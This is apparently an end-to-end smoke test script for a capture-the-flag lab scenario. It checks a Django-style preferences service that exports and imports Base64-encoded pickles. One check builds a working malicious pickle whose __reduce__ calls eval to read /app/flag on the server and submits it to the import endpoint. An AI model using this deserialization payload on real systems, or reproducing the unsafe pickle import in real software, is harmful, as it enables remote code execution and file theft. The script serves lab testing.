#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 6（deserialize-python-django）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查，且不泄露 flag
  2. 首页是中文“个人工作台偏好设置”业务页面，不含题面/Hint/Flag 表单/校验接口/漏洞提示
  3. 首页与偏好接口不直接泄露 flag
  4. /flag、/app/flag 不能通过 Web 访问（404）
  5. GET /api/preferences 返回默认偏好
  6. POST /api/preferences/export 对默认/自定义偏好生成 Base64 pickle 数据
  7. 导出串不包含 flag；导出接口拒绝非法偏好值
  8. 正常导入经过导出的偏好，返回 dict 并可应用
  9. 非法 Base64、非法 pickle、缺失 export 均返回 400
 10. /verify 对错误/缺失/空 flag 返回 passed=false
 11. 构造带 __reduce__ 的恶意 pickle，经 Base64 提交导入接口，通过 eval 读取 /app/flag，
     在 JSON 响应中以非 dict 字符串返回（即真实漏洞利用）
 12. /verify 接受漏洞利用得到的 flag；利用后健康检查与正常导出/导入仍然可用

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:8000 \
      --expected-flag "flag{dev_deserialize_python_django_2026}"

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import base64
import json
import pickle
import sys
import urllib.error
import urllib.request
from typing import Any

DEFAULT_PREFERENCES: dict[str, Any] = {
    "display_name": "林晓",
    "theme": "light",
    "language": "zh-CN",
    "density": "comfortable",
    "sidebar": True,
    "start_page": "overview",
}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    """Surface redirects as-is instead of following them."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


def make_opener(follow_redirects: bool = False) -> urllib.request.OpenerDirector:
    handlers: list[Any] = []
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers)


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 15.0,
) -> tuple[int, dict[str, str], str, str]:
    """Return (status, lower-case headers, body text, final url) for any HTTP status."""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return status, resp_headers, body, resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body, err.geturl()


def json_post(
    opener: urllib.request.OpenerDirector, url: str, payload: dict[str, Any]
) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(
        opener,
        "POST",
        url,
        data=data,
        headers={"Content-Type": "application/json; charset=utf-8", "Accept": "application/json"},
    )


def parse_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (ValueError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


def decode_export(encoded: str) -> tuple[Any, bytes]:
    """Decode a server-produced export in the test process.

    This is only used on exports the test itself asked the server to build from a
    fixed, trusted mapping; the malicious test pickle below is never unpickled in
    this process. It confirms the export format and lets us inspect its bytes.
    """
    raw = base64.b64decode(encoded, validate=True)
    return pickle.loads(raw), raw


class FlagReader:
    """Pickle payload: pickle.loads() calls eval('open(...).read()') on the server."""

    def __reduce__(self):
        return (eval, ("open('/app/flag', encoding='utf-8').read()",))


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="deserialize-python-django end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:8000", help="靶场实例访问地址（默认宿主端口 8000）")
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 flag（调度器注入值）；不填则使用漏洞利用实际得到的 flag 做 /verify",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    expected = args.expected_flag.strip()
    c = Checker()
    opener = make_opener(follow_redirects=False)

    print(f"=== deserialize-python-django smoke test | base={base} ===")

    # 1. 健康检查
    status, _, body, _ = call(opener, "GET", f"{base}/healthz")
    health = parse_json(body)
    c.check(
        "healthz returns 200 UP",
        status == 200 and health.get("status") == "UP",
        f"HTTP {status} {body.strip()}",
    )
    c.check(
        "healthz does not expose the runtime flag",
        (not expected) or (expected not in body),
        "no flag in health JSON",
    )

    # 2. 首页：业务页面，无题面/Hint/Flag 表单/校验接口/漏洞提示
    status, headers, page, _ = call(opener, "GET", f"{base}/")
    c.check(
        "home page renders the Chinese workbench preferences UI",
        status == 200
        and "text/html" in headers.get("content-type", "")
        and "<title>偏好设置 · 栖木工作台</title>" in page
        and 'id="preferences-form"' in page
        and "配置迁移" in page
        and 'id="export-btn"' in page
        and 'id="import-input"' in page,
        f"HTTP {status} bytes={len(page.encode('utf-8'))}",
    )
    forbidden_tokens = (
        "反序列化",
        "pickle",
        "Pickle",
        "题目",
        "题面",
        "Hint",
        "hint",
        "提交 Flag",
        "提交Flag",
        "Flag",
        "flag{",
        "/verify",
        "/app/flag",
        "靶场",
        "分值",
        "verifyForm",
        "CWE-502",
    )
    found_tokens = [token for token in forbidden_tokens if token in page]
    c.check(
        "home page contains no challenge hints, flag form or solution words",
        not found_tokens,
        f"unexpected={found_tokens}" if found_tokens else "business preferences page only",
    )
    c.check(
        "home page does not contain the expected flag",
        (not expected) or (expected not in page),
        "no flag in HTML",
    )

    # 3. 默认偏好接口
    status, _, body, _ = call(opener, "GET", f"{base}/api/preferences")
    prefs_api = parse_json(body)
    c.check(
        "GET /api/preferences returns the default profile",
        status == 200 and prefs_api.get("preferences") == DEFAULT_PREFERENCES,
        f"HTTP {status} preferences={prefs_api.get('preferences')}",
    )
    c.check(
        "preferences API does not expose the runtime flag",
        (not expected) or (expected not in body),
        "no flag in default preferences JSON",
    )

    # 4. flag 文件不能通过 Web 直接访问
    flag_status, _, _, _ = call(opener, "GET", f"{base}/flag")
    app_flag_status, _, _, _ = call(opener, "GET", f"{base}/app/flag")
    c.check(
        "flag file is not served by the web application",
        flag_status == 404 and app_flag_status == 404,
        f"GET /flag={flag_status} GET /app/flag={app_flag_status}",
    )

    # 5. 导出默认偏好：空请求体使用默认偏好
    status, _, body, _ = call(
        opener, "POST", f"{base}/api/preferences/export", data=b"",
        headers={"Content-Type": "application/json"},
    )
    export_default = parse_json(body)
    default_export = export_default.get("export", "") if isinstance(export_default.get("export"), str) else ""
    decoded_default: Any = None
    try:
        decoded_default, _ = decode_export(default_export)
    except Exception:
        decoded_default = None
    c.check(
        "export builds Base64 pickled preferences for the default profile",
        status == 200
        and export_default.get("ok") is True
        and export_default.get("preferences") == DEFAULT_PREFERENCES
        and decoded_default == DEFAULT_PREFERENCES,
        f"HTTP {status} export_len={len(default_export)} decoded_type={type(decoded_default).__name__}",
    )

    # 6. 导出自定义偏好
    custom = {
        "display_name": "周宁",
        "theme": "mint",
        "language": "en",
        "density": "compact",
        "sidebar": False,
        "start_page": "tasks",
    }
    status, _, body, _ = json_post(opener, f"{base}/api/preferences/export", {"preferences": custom})
    export_custom = parse_json(body)
    custom_export = export_custom.get("export", "") if isinstance(export_custom.get("export"), str) else ""
    decoded_custom: Any = None
    custom_raw = b""
    try:
        decoded_custom, custom_raw = decode_export(custom_export)
    except Exception:
        decoded_custom = None
    c.check(
        "export encodes submitted custom preferences as a pickled dict",
        status == 200
        and export_custom.get("ok") is True
        and export_custom.get("preferences") == custom
        and decoded_custom == custom,
        f"HTTP {status} export_len={len(custom_export)} decoded_type={type(decoded_custom).__name__}",
    )
    c.check(
        "export string does not embed the flag",
        (not expected) or (expected.encode("utf-8") not in custom_raw),
        "flag absent from exported data",
    )

    # 7. 导出接口自身的合法校验（不是 import 的漏洞点）
    invalid_theme = dict(custom, theme="neon")
    status, _, body, _ = json_post(
        opener, f"{base}/api/preferences/export", {"preferences": invalid_theme}
    )
    invalid_export = parse_json(body)
    c.check(
        "export rejects unsupported preference values with 400",
        status == 400 and invalid_export.get("ok") is False,
        f"HTTP {status} {body.strip()[:120]}",
    )

    # 8. 正常导入
    status, _, body, _ = json_post(opener, f"{base}/api/preferences/import", {"export": custom_export})
    normal_import = parse_json(body)
    c.check(
        "normal import restores the exported preferences",
        status == 200
        and normal_import.get("ok") is True
        and normal_import.get("resultType") == "dict"
        and normal_import.get("result") == custom
        and normal_import.get("applied") is True,
        f"HTTP {status} resultType={normal_import.get('resultType')} result={normal_import.get('result')}",
    )

    # 9. 异常输入
    status, _, body, _ = json_post(
        opener, f"{base}/api/preferences/import", {"export": "!!!not-valid-base64!!!"}
    )
    bad_base64 = parse_json(body)
    c.check(
        "import rejects invalid Base64 with 400",
        status == 400 and bad_base64.get("ok") is False,
        f"HTTP {status} {body.strip()[:120]}",
    )

    not_pickle = base64.b64encode(b"this is definitely not a pickle stream").decode("ascii")
    status, _, body, _ = json_post(opener, f"{base}/api/preferences/import", {"export": not_pickle})
    bad_pickle = parse_json(body)
    c.check(
        "import rejects a non-pickle Base64 payload with 400",
        status == 400 and bad_pickle.get("ok") is False,
        f"HTTP {status} {body.strip()[:120]}",
    )

    status, _, body, _ = json_post(opener, f"{base}/api/preferences/import", {"config": "missing-export"})
    missing_export = parse_json(body)
    c.check(
        "import treats a missing export field as 400",
        status == 400 and missing_export.get("ok") is False,
        f"HTTP {status} {body.strip()[:120]}",
    )

    # 10. /verify 负例
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": "flag{definitely_wrong}"})
    c.check(
        "/verify rejects a wrong flag",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )
    status, _, body, _ = json_post(opener, f"{base}/verify", {"not_flag": "x"})
    c.check(
        "/verify treats a missing flag field as not passed",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": ""})
    c.check(
        "/verify treats an empty flag as not passed",
        status == 200 and parse_json(body).get("passed") is False,
        f"HTTP {status} {body.strip()}",
    )

    # 11. 真实漏洞利用：恶意 pickle 的 __reduce__ 返回 (eval, ("open('/app/flag')...",))
    malicious_pickle = pickle.dumps(FlagReader(), protocol=4)
    malicious_export = base64.b64encode(malicious_pickle).decode("ascii")
    status, _, body, _ = json_post(
        opener, f"{base}/api/preferences/import", {"export": malicious_export}
    )
    exploit_data = parse_json(body)
    result = exploit_data.get("result")
    extracted = result.strip() if isinstance(result, str) else ""
    c.check(
        "malicious pickle executes via __reduce__ and returns a non-dict result",
        status == 200
        and exploit_data.get("ok") is True
        and exploit_data.get("resultType") == "str"
        and isinstance(result, str)
        and bool(extracted),
        f"HTTP {status} resultType={exploit_data.get('resultType')} "
        f"applied={exploit_data.get('applied')} export_len={len(malicious_export)}",
    )
    flag_ok = (extracted == expected) if expected else (len(extracted) >= 8 and " " not in extracted)
    c.check(
        "exploit returns the runtime flag from /app/flag",
        flag_ok,
        f"expected={expected or '(not provided)'} extracted={extracted}",
    )

    # 12. /verify 正例：只能使用漏洞利用得到的 flag
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": extracted})
    c.check(
        "/verify accepts the flag extracted through the malicious pickle",
        status == 200 and parse_json(body).get("passed") is True,
        f"HTTP {status} {body.strip()}",
    )

    # 13. 利用后服务与正常迁移流程不被破坏
    health_status, _, health_body, _ = call(opener, "GET", f"{base}/healthz")
    export_status, _, export_body, _ = json_post(opener, f"{base}/api/preferences/export", {})
    after_export = parse_json(export_body)
    after_token = after_export.get("export", "") if isinstance(after_export.get("export"), str) else ""
    import_status, _, import_body, _ = json_post(
        opener, f"{base}/api/preferences/import", {"export": after_token}
    )
    after_import = parse_json(import_body)
    c.check(
        "health and normal export/import still work after the exploit",
        health_status == 200
        and parse_json(health_body).get("status") == "UP"
        and export_status == 200
        and import_status == 200
        and after_import.get("ok") is True
        and after_import.get("result") == DEFAULT_PREFERENCES,
        f"health={health_status} export={export_status} import={import_status} "
        f"restored={after_import.get('result')}",
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
